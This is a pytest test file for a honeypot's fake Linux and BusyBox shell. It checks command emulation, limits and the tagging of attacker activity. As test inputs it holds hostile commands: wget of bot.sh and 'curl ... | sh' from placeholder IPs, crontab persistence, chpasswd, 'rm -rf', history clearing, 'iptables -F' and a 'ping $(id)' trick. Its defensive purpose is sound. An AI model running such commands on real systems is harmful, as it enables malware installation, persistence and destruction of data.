from collections.abc import Callable

import pytest

from honeypot.deception.shell import CommandRecord, Shell
from honeypot.deception.shell.shell import MAX_GENERATED_OUTPUT, MAX_TERMINAL_OUTPUT
from honeypot.deception.system import SystemProfile, load_builtin_system_profile


@pytest.fixture(scope="module")
def profile() -> SystemProfile:
    return load_builtin_system_profile("ubuntu-server")


ShellFactory = Callable[..., Shell]


@pytest.fixture
def records() -> list[CommandRecord]:
    return []


@pytest.fixture
def make_shell(profile: SystemProfile, records: list[CommandRecord]) -> ShellFactory:
    def make(**options: object) -> Shell:
        return Shell(profile, client_address="203.0.113.5", on_command=records.append, **options)  # type: ignore[arg-type]

    return make


@pytest.fixture
def shell(make_shell: ShellFactory) -> Shell:
    return make_shell()


def run(shell: Shell, command: str) -> str:
    output, _ = shell.execute(command)
    return output.decode("utf-8", "surrogateescape")


def test_expansion(shell: Shell) -> None:
    assert (
        run(shell, """echo "a  b" 'c $HOME' $HOME ~ ~/x""") == "a  b c $HOME /root /root /root/x\n"
    )
    assert run(shell, "x=5; echo ${x}y $((x * 2 + 1)) $(echo sub) `echo tick`") == (
        "5y 11 sub tick\n"
    )
    assert run(shell, "v='one two'; for w in $v; do echo [$w]; done") == "[one]\n[two]\n"
    assert run(shell, 'v="one two"; for w in "$v"; do echo [$w]; done') == "[one two]\n"
    assert run(shell, "echo /etc/host*") == "/etc/hostname /etc/hosts\n"
    assert run(shell, "echo $((1/0)); echo after") == (
        '-bash: 1/0: division by 0 (error token is "0")\nafter\n'
    )


def test_status_and_conditionals(shell: Shell) -> None:
    assert run(shell, "false || echo ok && echo yes") == "ok\nyes\n"
    assert run(shell, "true && false; echo $?") == "1\n"
    assert run(shell, "nosuch; echo $?") == "nosuch: command not found\n127\n"
    _, status = shell.execute("ls /nonexistent")
    assert status == 2


def test_for_loops(shell: Shell) -> None:
    assert run(shell, "for a in x86 arm; do echo get-$a; done && echo ok") == (
        "get-x86\nget-arm\nok\n"
    )
    assert run(shell, "for i in a b; do for j in 1 2; do echo $i$j; done; done") == (
        "a1\na2\nb1\nb2\n"
    )
    assert run(shell, "for i in $(seq 1 5); do echo $i; done | wc -l") == "5\n"
    assert run(shell, "for i in b a; do echo $i; done > /tmp/l; sort /tmp/l") == "a\nb\n"
    assert run(shell, "for i in 1; do echo $i") == "-bash: syntax error: unexpected end of file\n"
    assert run(shell, "for 1x in a; do echo; done") == "-bash: `1x': not a valid identifier\n"


def test_files_are_private_to_the_session(make_shell: ShellFactory) -> None:
    first = make_shell()
    second = make_shell()
    assert run(first, "echo hi > /tmp/f; echo more >> /tmp/f; cat /tmp/f") == "hi\nmore\n"
    assert run(second, "cat /tmp/f") == "cat: /tmp/f: No such file or directory\n"


def test_text_pipelines(shell: Shell) -> None:
    assert run(shell, "grep root /etc/passwd | cut -d: -f1,7") == "root:/bin/bash\n"
    assert run(shell, "printf 'b\\na\\nb\\n' | sort | uniq -c") == "      1 a\n      2 b\n"
    assert run(shell, "free -m | grep Mem | awk '{print $1}'") == "Mem:\n"
    assert run(shell, "seq 10 | tail -2 | head -1") == "9\n"
    assert run(shell, "echo YWJj | base64 -d") == "abc"
    assert run(shell, "echo hello | tr a-z A-Z | sed 's/HELLO/hi/'") == "hi\n"


def test_system_information(shell: Shell, profile: SystemProfile) -> None:
    assert run(shell, "whoami; id; hostname; uname -m; nproc") == (
        "root\nuid=0(root) gid=0(root) groups=0(root)\nweb01\nx86_64\n2\n"
    )
    assert run(shell, "uname -a").startswith("Linux web01 5.4.0-169-generic #187-Ubuntu SMP ")
    assert "Xeon(R) CPU E5-2676 v3" in run(shell, "cat /proc/cpuinfo")
    assert run(shell, "cat /etc/hostname") == "web01\n"
    assert run(shell, "cd /dev/shm && pwd") == "/dev/shm\n"


def test_root_cannot_be_removed(shell: Shell) -> None:
    assert run(shell, "rm -rf /") == (
        "rm: it is dangerous to operate recursively on '/'\n"
        "rm: use --no-preserve-root to override this failsafe\n"
    )
    assert run(shell, "ls /etc/hostname") == "/etc/hostname\n"


def test_execution_of_files(shell: Shell) -> None:
    assert run(shell, "cp /usr/bin/uname /tmp/uname; /tmp/uname") == "Linux\n"
    assert run(shell, "printf '\\x7fELF\\x01\\x01' > /tmp/arm; chmod +x /tmp/arm; /tmp/arm") == (
        "-bash: /tmp/arm: cannot execute binary file: Exec format error\n"
    )
    assert run(shell, "./missing") == "-bash: ./missing: No such file or directory\n"
    script = "printf '#!/bin/sh\\necho one\\nuname -s\\n' > /tmp/s.sh; sh /tmp/s.sh"
    assert run(shell, script) == "one\nLinux\n"


def test_network_commands_only_pretend(shell: Shell) -> None:
    output = run(shell, "wget http://203.0.113.9/bot.sh -O /tmp/bot.sh")
    assert "Connecting to 203.0.113.9:80... failed: Connection refused." in output
    assert run(shell, "ls /tmp/bot.sh") == (
        "ls: cannot access '/tmp/bot.sh': No such file or directory\n"
    )
    _, status = shell.execute("curl -s http://198.51.100.1/x")
    assert status != 0


@pytest.mark.parametrize(
    ("command", "tags"),
    [
        ("uname -a", {"command:recon"}),
        ("cat /etc/passwd", {"command:recon"}),
        ("wget http://203.0.113.9/x", {"command:download"}),
        ("curl http://203.0.113.9/x | sh", {"command:download", "command:execution"}),
        ("echo '* * * * * /tmp/x' | crontab -", {"command:persistence"}),
        ("echo root:x | chpasswd", {"command:credential-change"}),
        ("touch /tmp/x; chmod 755 /tmp/x", {"command:execution"}),
        ("mkdir -p /root/.ssh; chmod 700 /root/.ssh", set()),
        ("rm -rf /var", {"command:destruction"}),
        ("history -c; unset HISTFILE", {"command:evasion"}),
        ("iptables -F", {"command:evasion"}),
        ("nosuch", {"command:unknown"}),
    ],
)
def test_commands_are_tagged(
    shell: Shell, records: list[CommandRecord], command: str, tags: set[str]
) -> None:
    shell.execute(command)
    (record,) = records
    assert set(record.tags) == tags
    assert record.command == command
    assert record.working_directory == "/root"


def test_script_lines_are_recorded(shell: Shell, records: list[CommandRecord]) -> None:
    run(shell, "printf 'echo a\\n# note\\nwhoami\\n' > /tmp/s; bash /tmp/s")
    assert [(record.command, record.tags) for record in records] == [
        ("echo a", ("command:script",)),
        ("whoami", ("command:recon", "command:script")),
        # The line that ran the script carries the tags of the script's lines too.
        (
            "printf 'echo a\\n# note\\nwhoami\\n' > /tmp/s; bash /tmp/s",
            ("command:execution", "command:recon"),
        ),
    ]


def test_password_change_prompts(shell: Shell, records: list[CommandRecord]) -> None:
    first = shell.feed("passwd")
    assert first.data == b"New password: "
    assert first.echo is False
    second = shell.feed("hunter2")
    assert second.data == b"\nRetype new password: "
    third = shell.feed("hunter2")
    assert third.data == b"\npasswd: password updated successfully\n"
    assert third.echo is True
    assert [(record.command, record.prompt) for record in records] == [
        ("passwd", None),
        ("hunter2", "New password:"),
        ("hunter2", "Retype new password:"),
    ]


def test_exit_and_prompt(shell: Shell) -> None:
    assert shell.prompt() == "root@web01:~# "
    shell.feed("cd /var/log")
    assert shell.prompt() == "root@web01:/var/log# "
    result = shell.feed("exit 3")
    assert result.exited
    assert result.data == b"logout\n"
    assert shell.status == 3


def test_other_users(make_shell: ShellFactory) -> None:
    ubuntu = make_shell(username="ubuntu")
    assert ubuntu.prompt() == "ubuntu@web01:~$ "
    assert run(ubuntu, "cat /etc/shadow") == "cat: /etc/shadow: Permission denied\n"
    assert run(ubuntu, "touch /etc/x") == "touch: cannot touch '/etc/x': Permission denied\n"


def test_non_interactive_errors_name_the_line(make_shell: ShellFactory) -> None:
    batch = make_shell(interactive=False)
    assert run(batch, "./missing") == "bash: line 1: ./missing: No such file or directory\n"


def test_output_and_work_are_bounded(shell: Shell) -> None:
    output, _ = shell.execute("yes")
    assert len(output) == MAX_TERMINAL_OUTPUT
    output, _ = shell.execute("yes > /dev/null; echo done")
    assert output == b"done\n"
    output, status = shell.execute("for i in $(seq 1 100000); do echo $i; done | tail -1")
    assert status == 1
    assert len(output) <= MAX_GENERATED_OUTPUT
    output, _ = shell.execute("alias a=b; alias b=a; a")
    assert output.endswith(b": command not found\n")
    assert shell.execute('eval \'eval "eval \\"eval echo deep\\""\'')[0] == b""


def test_quota_limits_writes(make_shell: ShellFactory) -> None:
    small = make_shell(max_bytes=1024)
    assert run(small, "head -c 2000 /dev/zero > /tmp/big") == (
        "-bash: /tmp/big: No space left on device\n"
    )


# Embedded systems


@pytest.fixture
def device(records: list[CommandRecord]) -> Shell:
    profile = load_builtin_system_profile("embedded-linux")
    return Shell(profile, interactive=False, on_command=records.append)


def test_embedded_shell_looks_like_busybox(device: Shell) -> None:
    assert run(device, "echo $0 $SHELL $BASH_VERSION") == "sh /bin/sh\n"
    assert run(device, "bash") == "sh: bash: not found\n"
    assert run(device, "./x") == "sh: ./x: not found\n"
    assert run(device, "/bin") == "sh: /bin: Permission denied\n"
    assert run(device, "cd /x") == "sh: cd: line 0: can't cd to /x: No such file or directory\n"
    assert run(device, "cat /x") == "cat: can't open '/x': No such file or directory\n"
    assert run(device, "ls /x") == "ls: /x: No such file or directory\n"
    assert run(device, "busybox").startswith("BusyBox v1.36.1 (")
    assert run(device, "/bin/busybox MIRAI") == "MIRAI: applet not found\n"
    assert run(device, "uname -a").endswith(" mips GNU/Linux\n")
    prompt = Shell(device.profile)
    assert prompt.prompt() == "~ # "
    prompt.feed("cd /tmp")
    assert prompt.prompt() == "/tmp # "


def test_embedded_tools_do_not_mention_ubuntu(device: Shell) -> None:
    commands = "dmesg; mount; df; df -h; free; top; ps; ifconfig; route; uname -a; env; uptime"
    output = run(device, commands + "; cat /etc/* /proc/version /proc/mounts")
    for word in ("ubuntu", "bash", "ext4", "intel", "sshd", "not found"):
        assert word not in output.lower()
    assert run(device, "ps").startswith("  PID USER       VSZ STAT COMMAND\n    1 root      1496 S")
    assert "Mem: " in run(device, "top").splitlines()[0]
    assert "/dev/root on / type jffs2 (rw,relatime)\n" in run(device, "mount")
    assert "inet addr:192.168.1.1  Bcast:192.168.1.255" in run(device, "ifconfig")


def test_embedded_network_tools_only_pretend(device: Shell) -> None:
    assert run(device, "wget http://198.51.100.9:81/x") == (
        "Connecting to 198.51.100.9:81 (198.51.100.9:81)\n"
        "wget: can't connect to remote host (198.51.100.9): Connection refused\n"
    )
    assert run(device, "wget http://host.example/x") == "wget: bad address 'host.example'\n"
    assert run(device, "tftp -g -r x 198.51.100.9") == "tftp: timeout\n"
    assert run(device, "ftpget 198.51.100.9 a b") == (
        "ftpget: can't connect to remote host (198.51.100.9): Connection refused\n"
    )
    assert "Usage: wget " in run(device, "wget")
    assert "100% packet loss" in run(device, "ping -c 2 198.51.100.9")
    assert "2 packets received, 0% packet loss" in run(device, "ping -c 2 192.168.1.1")
    # The first operand is the host, which attackers use to read command output.
    assert run(device, "ping $(id)") == "ping: bad address 'uid=0(root)'\n"


def test_lines_of_a_command_run_one_by_one(shell: Shell) -> None:
    assert run(shell, "echo a\necho b") == "a\nb\n"
    assert run(shell, "cat <<E >/tmp/x\none\ntwo\nE\nwc -l </tmp/x") == "2\n"
